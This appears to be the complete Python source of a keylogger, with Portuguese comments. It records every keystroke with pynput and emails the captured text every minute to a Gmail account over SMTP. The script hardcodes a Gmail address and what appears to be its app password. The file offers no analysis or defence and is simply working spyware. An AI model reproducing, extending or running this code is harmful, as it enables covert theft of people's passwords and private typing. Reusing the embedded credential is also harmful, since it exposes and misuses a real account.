from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer, Lock

log = ""
log_lock = Lock()

#Configurar email
EMAIL_ORIGEM = "tescyber@gmail.com"
EMAIL_DESTINO = "tescyber@gmail.com"
SENHA_EMAIL = "ojjp ncwn pjdt ryol"

def enviar_email():
    global log 
    # Agendar o próximo envio imediatamente para garantir periodicidade
    # mesmo se o envio atual demorar ou falhar
    Timer(60, enviar_email).start()

    # Garantir consistência na leitura/limpeza do log (Thread-safe)
    with log_lock:
        if not log:
            return
        current_log = log
        log = ""

    msg = MIMEText(current_log, 'plain', 'utf-8')
    msg['Subject'] = "Dados capturados pelo Keylogger"
    msg['From'] = EMAIL_ORIGEM
    msg['To'] = EMAIL_DESTINO

    try:
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print(f"Erro ao enviar email: {e}")
        # Opcional: salvar em arquivo local se falhar para não perder dados
        # with open("failed_log.txt", "a", encoding="utf-8") as f: f.write(current_log)

def on_press(key):
    global log
    try:
        # key.char apenas existe para teclas que produzem caractere
        if key.char:
            with log_lock:
                log += key.char 
            return

    except AttributeError:
        pass

    # Tratar teclas especiais fora do try/except de char
    if key == keyboard.Key.space:
        char_to_add = " "
    elif key == keyboard.Key.enter:
        char_to_add = "\n"
    elif key == keyboard.Key.tab:
        char_to_add = "\t"
    elif key == keyboard.Key.backspace:
        char_to_add = "[BACKSPACE]"
    elif key == keyboard.Key.delete:
        char_to_add = "[DELETE]"
    elif key == keyboard.Key.up:
        char_to_add = "[UP]"
    elif key == keyboard.Key.down:
        char_to_add = "[DOWN]"
    elif key == keyboard.Key.left:
        char_to_add = "[LEFT]"
    elif key == keyboard.Key.right:
        char_to_add = "[RIGHT]"
    else:
        # Ignorar modificadores (ctrl, shift, alt) e outras teclas de sistema
        # Se quiser registrar modificadores, adicione if/elif aqui
        return

    with log_lock:
        log += char_to_add

# Iniciar o keylogger e o envio automatico  
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()